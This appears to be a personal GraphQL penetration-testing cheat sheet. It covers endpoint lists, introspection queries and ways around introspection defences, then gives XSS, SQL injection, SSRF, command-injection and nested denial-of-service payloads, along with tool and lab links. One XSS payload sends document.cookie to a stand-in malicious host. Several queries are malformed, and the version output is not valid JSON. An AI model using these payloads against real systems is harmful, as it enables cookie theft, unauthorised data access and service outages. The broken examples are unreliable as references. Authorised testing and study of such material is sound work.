Graphql
# Common Endpoints 

/graphql
/graphiql
/api/graphiql
/graphiql/api
/graphql.php
/graphql/console
/api
/api/graphql
/graphql/api
/qql
/graphql/graphql

there are several layers we need to test in a GraphQL API:
    schema - testing your type definitions
    queries and mutations - testing the definition of your queries and mutations, isolated from the actual execution logic
    resolvers - testing the last bit, the Javascript functions that resolve the queries and mutatio

# Http Header Example:
    {
        "query": "\n { \n projects { \n id\n name\n deescription\n }\n } \n"
    }

# Actual Header 
    {
        projects{
            id -> Fields
            name -> Fields
            description -> Fields
        }
    }
# All Query availble
    - Header in json format
        {
            "query": "\n __schema{ \n projects { \n id\n name\n deescription\n }\n } \n"
        }

    - Actual decoded formaat

        {
            __schema{
                querytype{
                    name{
                        fields{
                            name
                        }
                    }
                }
            }
        }   
    
# Mutation available (Updatee,delete etc avaailble)

    - Actual format
     {
            __schema{
                mutationtype{
                    name{
                        fields{
                            name
                        }
                    }
                }
            }
        }



# Queries

# Show me all the data types available in your API.

- Actual Data             
query { 
  __schema {
    types {
      name
    }
  }
}

- Request Body 
{
  "query": "query { __schema { types { name } } }"
}

- In Response We Might Find Like 
{
  "data": {
    "__schema": {
      "types": [
        {
          "name": "Query"
        },
        {
          "name": "String"
        },
        {
          "name": "ID"
        },
        {
          "name": "Mutation"
        },
        {
          "name": "Episode"
        }
      ]
    }
  }
}
- This will return all the available objects

# Fetching details of Fields within the objects

- Actual Data

{
    __type(name: "ID"){
        name
        fields{
            name
        }
    }
}

- Header JSON Format

{
  "query": "query {\n  __type(name: \"ID\") {\n    name\n    fields {\n      name\n    }\n  }\n}"
}

# Fetch the name and what kind of the fields

- Actual Data
{
    __type(name: "UserObject"){
        name
        fields{
            name
            type{
                name
                kind
            }
        }
    }

}

- header JSON 

{
  "query": "query {\n  __type(name: \"UserObject\") {\n    name\n    fields {\n      name\n      type {\n        name\n        kind\n      }\n    }\n  }\n}"
}

# Find All available queries

- Actual Data

__schema{
    queryType{
        fields{
            name
            description
        }
    }
}

- Header JSON Format
{
  "query": "query {\n  __schema {\n    queryType {\n      fields {\n        name\n        description\n      }\n    }\n  }\n}"
}



# Interspect any type that are available.

- Actual Data
query {
  __schema {
    queryType {
      name
    }
  }
}


- Header Boody
{
  "query": "query { __schema { queryType { name } } }"
}

- Expected Response
{
  "data": {
    "__schema": {
      "queryType": {
        "name": "Query"
      }
    }
  }
}

- Interspect a single type 

# Types and description

- Actual data
{
    __schema{
        types{
            kind
            name
            description
        }
    }
}

- JSON header format
{
  "query": "{ __schema { types { kind name description } } }"
}

# Version Detection
- Actual Data
query{
    version
}

- Http header request body
{
    "query":"query{\r\n version\r\n}"
}

- Expected Version output
{
    "data":{
        "version": 3.6.5
    }
}



# EnumValues

- Actual Data

{
    __schema{
        types{
            name
            kind
            enumvalues{
                name
                description
            }
        }
    }
}


- Header Body

{
  "query": "query {\n  __schema {\n    types {\n      name\n      kind\n      enumValues {\n        name\n        description\n      }\n    }\n  }\n}"
}

# Full Interospection Query

- Actual Data

   query IntrospectionQuery {
    __schema {
        queryType {
            name
        }
        mutationType {
            name
        }
        subscriptionType {
            name
        }
        types {
            ...FullType
        }
        directives {
            name
            description
            locations
            args {
                ...InputValue
            }
        }
    }
}

fragment FullType on __Type {
    kind
    name
    description
    fields(includeDeprecated: true) {
        name
        description
        args {
            ...InputValue
        }
        type {
            ...TypeRef
        }
        isDeprecated
        deprecationReason
    }
    inputFields {
        ...InputValue
    }
    interfaces {
        ...TypeRef
    }
    enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
    }
    possibleTypes {
        ...TypeRef
    }
}

fragment InputValue on __InputValue {
    name
    description
    type {
        ...TypeRef
    }
    defaultValue
}

fragment TypeRef on __Type {
    kind
    name
    ofType {
        kind
        name
        ofType {
            kind
            name
            ofType {
                kind
                name
            }
        }
    }
}

- Request Body

{
  "query": "query IntrospectionQuery {\n  __schema {\n    queryType {\n      name\n    }\n    mutationType {\n      name\n    }\n    subscriptionType {\n      name\n    }\n    types {\n      ...FullType\n    }\n    directives {\n      name\n      description\n      args {\n        ...InputValue\n      }\n      onOperation\n      onFragment\n      onField\n    }\n  }\n}\n\nfragment FullType on __Type {\n  kind\n  name\n  description\n  fields(includeDeprecated: true) {\n    name\n    description\n    args {\n      ...InputValue\n    }\n    type {\n      ...TypeRef\n    }\n    isDeprecated\n    deprecationReason\n  }\n  inputFields {\n    ...InputValue\n  }\n  interfaces {\n    ...TypeRef\n  }\n  enumValues(includeDeprecated: true) {\n    name\n    description\n    isDeprecated\n    deprecationReason\n  }\n  possibleTypes {\n    ...TypeRef\n  }\n}\n\nfragment InputValue on __InputValue {\n  name\n  description\n  type {\n    ...TypeRef\n  }\n  defaultValue\n}\n\nfragment TypeRef on __Type {\n  kind\n  name\n  ofType {\n    kind\n    name\n    ofType {\n      kind\n      name\n      ofType {\n        kind\n        name\n      }\n    }\n  }\n}"
}


# Interospection

{__schema{queryType{name}mutationType{name}subscriptionType{name}types{…FullType}directives{name description locations args{…InputValue}}}}fragment FullType on __Type{kind name description fields(includeDeprecated :true){name description args{…InputValue}type{…TypeRef}isDeprecated deprecationReason}inputFields{…InputValue}interfaces{…TypeRef}enumValues(includeDeprecated :true){name description isDeprecated deprecationReason}possibleTypes{…TypeRef}}fragment InputValue on __InputValue{name description type{…TypeRef}defaultValue}fragment TypeRef on __Type{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name}}}}}}}}

- https://www.vaadata.com/blog/graphql-api-vulnerabilities-common-attacks-and-security-tips/#graphql-schema


# Inline Interospection
/?query=fragment%20FullType%20on%20Type%20{+%20%20kind+%20%20name+%20%20description+%20%20fields%20{+%20%20%20%20name+%20%20%20%20description+%20%20%20%20args%20{+%20%20%20%20%20%20...InputValue+%20%20%20%20}+%20%20%20%20type%20{+%20%20%20%20%20%20...TypeRef+%20%20%20%20}+%20%20}+%20%20inputFields%20{+%20%20%20%20...InputValue+%20%20}+%20%20interfaces%20{+%20%20%20%20...TypeRef+%20%20}+%20%20enumValues%20{+%20%20%20%20name+%20%20%20%20description+%20%20}+%20%20possibleTypes%20{+%20%20%20%20...TypeRef+%20%20}+}++fragment%20InputValue%20on%20InputValue%20{+%20%20name+%20%20description+%20%20type%20{+%20%20%20%20...TypeRef+%20%20}+%20%20defaultValue+}++fragment%20TypeRef%20on%20Type%20{+%20%20kind+%20%20name+%20%20ofType%20{+%20%20%20%20kind+%20%20%20%20name+%20%20%20%20ofType%20{+%20%20%20%20%20%20kind+%20%20%20%20%20%20name+%20%20%20%20%20%20ofType%20{+%20%20%20%20%20%20%20%20kind+%20%20%20%20%20%20%20%20name+%20%20%20%20%20%20%20%20ofType%20{+%20%20%20%20%20%20%20%20%20%20kind+%20%20%20%20%20%20%20%20%20%20name+%20%20%20%20%20%20%20%20%20%20ofType%20{+%20%20%20%20%20%20%20%20%20%20%20%20kind+%20%20%20%20%20%20%20%20%20%20%20%20name+%20%20%20%20%20%20%20%20%20%20%20%20ofType%20{+%20%20%20%20%20%20%20%20%20%20%20%20%20%20kind+%20%20%20%20%20%20%20%20%20%20%20%20%20%20name+%20%20%20%20%20%20%20%20%20%20%20%20%20%20ofType%20{+%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20kind+%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20name+%20%20%20%20%20%20%20%20%20%20%20%20%20%20}+%20%20%20%20%20%20%20%20%20%20%20%20}+%20%20%20%20%20%20%20%20%20%20}+%20%20%20%20%20%20%20%20}+%20%20%20%20%20%20}+%20%20%20%20}+%20%20}+}++query%20IntrospectionQuery%20{+%20%20schema%20{+%20%20%20%20queryType%20{+%20%20%20%20%20%20name+%20%20%20%20}+%20%20%20%20mutationType%20{+%20%20%20%20%20%20name+%20%20%20%20}+%20%20%20%20types%20{+%20%20%20%20%20%20...FullType+%20%20%20%20}+%20%20%20%20directives%20{+%20%20%20%20%20%20name+%20%20%20%20%20%20description+%20%20%20%20%20%20locations+%20%20%20%20%20%20args%20{+%20%20%20%20%20%20%20%20...InputValue+%20%20%20%20%20%20}+%20%20%20%20}+%20%20}+}

# Bypass Graphql interspection defense
- Actual Data
{
    "query": "query{__schema
    {queryType{name}}}"
}
- Try with different http methods(GET,POST etc)
- Add Content Type x-www-form-urlencoded.




- Resource
    - {"query": "query IntrospectionQuery{__schema{queryType{name}mutationType{name}subscriptionType{name}types{...FullType}directives{name description locations args{...InputValue}}}}fragment FullType on __Type{kind name description fields(includeDeprecated:true){name description args{...InputValue}type{...TypeRef}isDeprecated deprecationReason}inputFields{...InputValue}interfaces{...TypeRef}enumValues(includeDeprecated:true){name description isDeprecated deprecationReason}possibleTypes{...TypeRef}}fragment InputValue on __InputValue{name description type{...TypeRef}defaultValue}fragment TypeRef on __Type{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name}}}}}}}}"}


# Medusa Grapphql Query
- https://gist.github.com/craigbeck/b90915d49fda19d5b2b17ead14dcd6da?permalink_comment_id=3595434
- https://github.com/medusa0xf/GraphQL-Introspection-Query/blob/master/introspec_query
- https://escape.tech/blog/cross-site-scripting-xss-in-graphql/
- https://payatu.com/blog/graphql-exploitation-part-3/?ref=escape.tech
- https://www.youtube.com/watch?v=fA81OFu9BVY&t=135s
- https://www.vaadata.com/blog/graphql-api-vulnerabilities-common-attacks-and-security-tips/

# Grapphql Woordlist

- https://github.com/danielmiessler/SecLists/blob/fe2aa9e7b04b98d94432320d09b5987f39a17de8/Discovery/Web-Content/graphql.txt

# Graphql Visualizer
https://nathanrandal.com/graphql-visualizer/



query{
    country{
        name
        currency
    }
}


# Graphql XSS injection

-actual data

mutation {
  changeUserInfo(
    id: "2"
    name: "John Doe",
    bio: "'<script>alert();</script>//"
  ) {
    id
    name
    email
    bio
  }
}

- Another xss

query{
    myInfo(veterinaryID:"<script>alert()</script>" accessToken:"ey....."){
        name 
        id 
        popularity
    }
}

- <iframe %00 src=\"javascript:prompt(1)\"%00>
  - %00 to bypass the blacklist
  - \” to pass double quotes inside a GraphQL input field
  - adding a %00 (null byte) before “>” did not sanitize the keyword.


- https://example.com/resource?id=<img%20src="x"%20onerror='fetch("https://malicioussite.com",{method:"POST",body:"document.cookie"})'/>


# Graphql SQL injection

query {
  userInfo(id: "admin' OR '1'='1'") {
    id
    name
    email
    bio
  }
}

- Another Query
query{
    dogs{namePrefix: "ab or '1' = '1' or 'S"}{
        id
        name
        veterinary{
            id 
            name
        }
    }
}

# graaphql SSRF

mutation {
  getUrlData(url: "http://172.16.1.222/private_data") {
    id
    name
    email
    bio
  }
}


# Grpphql Commaand Injectioon

mutation {
  changeUserInfo(
    id: "2"
    name: "John Doe",
    wget: "https://example.com/img.png&ls"
  ) {
    id
    name
    email
    bio
  }
}



# Resource Exhaustion


query dos {
  allDogs(onlyFree: false, limit: 1000000) {
    id
    name
    veterinary {
      id
      name
      dogs {
        id
        name
        veterinary {
          id
          name
          dogs {
            id
            name
            veterinary {
              id
              name
              dogs {
                id
                name
                veterinary {
                  id
                  name
                  dogs {
                    id
                    name
                    veterinary {
                      id
                      name
                      dogs {
                        id
                        name
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}

# Error Generating
?query={__schema}
?query={}
?query={thisdefinitelydoesnotexist}


# Resources    
    https://portswigger.net/web-security/graphql/what-is-graphql
    https://www.assetnote.io/resources/research/exploiting-graphql
    https://portswigger.net/web-security/graphql
    https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/graphql
    https://the-bilal-rizwan.medium.com/graphql-common-vulnerabilities-how-to-exploit-them-464f9fdce696
    https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/12-API_Testing/01-Testing_GraphQL
    https://cyberw1ng.medium.com/graphql-api-vulnerabilities-in-web-app-penetration-testing-2023-69821f5edc32
    https://anugrahsr.in/graphql-pentesting-for-dummies_part1/
    https://escape.tech/blog/pentest101/
    https://escape.tech/blog/pentesting102/

# Tools 

Tools Used for GraphQL :
    graphw00f : https://github.com/dolevf/graphw00f
    graphql : https://github.com/doyensec/inql
    GraphQL IDE : https://graphql-kit.com/graphql-voyager/
    GraphQL IDE : https://github.com/graphql/graphiql
    Online: https://lucasconstantino.github.io/graphiql-online/
    Graphqlmap
    Graphql-path-enum - Understand Large Graph


# GraphQL Pentesting Videos:

    https://www.youtube.com/watch?v=xrFB9SU48Qw&list=PLFh6J1ZHhqNhfSVt4WaF9GgOCOq9PYYBa&ab_channel=RahulShettyAcademy

    https://www.youtube.com/watch?v=jyjGneKJynk&list=PLbyncTkpno5HqX1h2MnV6Qt4wvTb8Mpol&index=13&ab_channel=InsiderPhD

    https://www.youtube.com/watch?v=viWzbPuGqpo&list=PLbyncTkpno5HqX1h2MnV6Qt4wvTb8Mpol&index=14&ab_channel=InsiderPhD

    https://www.howtographql.com/basics/0-introduction/

# GraphQL Vulnerable Lab:

    DVGA — https://github.com/dolevf/Damn-Vulnerable-GraphQL-Application
    PortsSwigger : https://portswigger.net/web-security/graphql
    poc-graphql : https://github.com/righettod/poc-graphql
    Vul-graphql-api : https://github.com/stackhawk/vuln-graphql-api


# Vulnerability scanners

    https://github.com/dolevf/graphql-cop: Test common misconfigurations of graphql endpoints
    https://github.com/assetnote/batchql: GraphQL security auditing script with a focus on performing batch GraphQL queries and mutations.
    https://github.com/dolevf/graphw00f: Fingerprint the graphql being used
    https://github.com/gsmith257-cyber/GraphCrawler: Toolkit that can be used to grab schemas and search for sensitive data, test authorization, brute force schemas, and find paths to a given type.
    https://blog.doyensec.com/2020/03/26/graphql-scanner.html: Can be used as standalone or Burp extension.
    https://github.com/swisskyrepo/GraphQLmap: Can be used as a CLI client also to automate attacks: python3 graphqlmap.py -u http://example.com/graphql --inject
    https://gitlab.com/dee-see/graphql-path-enum: Tool that lists the different ways of reaching a given type in a GraphQL schema.
    https://github.com/doyensec/GQLSpection: The Successor of Standalone and CLI Modes os InQL
    https://github.com/doyensec/inql: Burp extension or python script for advanced GraphQL testing. The Scanner is the core of InQL v5.0, where you can analyze a GraphQL endpoint or a local introspection schema file. It auto-generates all possible queries and mutations, organizing them into a structured view for your analysis. The Attacker component lets you run batch GraphQL attacks, which can be useful for circumventing poorly implemented rate limits: python3 inql.py -t http://example.com/graphql -o output.json
    https://github.com/nikitastupin/clairvoyance: Try to get the schema even with introspection disabled by using the help of some Graphql databases that will suggest the names of mutations and parameters.

Scripts to exploit common vulnerabilities

    https://github.com/reycotallo98/pentestScripts/tree/main/GraphQLDoS: Collection of scripts for exploiting denial-of-service vulnerabilities in vulnerable graphql environments.



# References

    https://jondow.eu/practical-graphql-attack-vectors/
    https://medium.com/@the.bilal.rizwan/graphql-common-vulnerabilities-how-to-exploit-them-464f9fdce696
    https://medium.com/@apkash8/graphql-vs-rest-api-model-common-security-test-cases-for-graphql-endpoints-5b723b1468b4
    http://ghostlulz.com/api-hacking-graphql/
    https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/GraphQL%20Injection/README.md
    https://medium.com/@the.bilal.rizwan/graphql-common-vulnerabilities-how-to-exploit-them-464f9fdce696
    https://portswigger.net/web-security/graphql
    https://github.com/advisories/GHSA-5gc2-7c65-8fq8
    https://github.com/escape-tech/graphql-armor
    https://blog.doyensec.com/2025/12/02/inql-v610.html
    https://github.com/nicholasaleks/graphql-threat-matrix


# Practice
    - https://graphql.org/swapi-graphql/

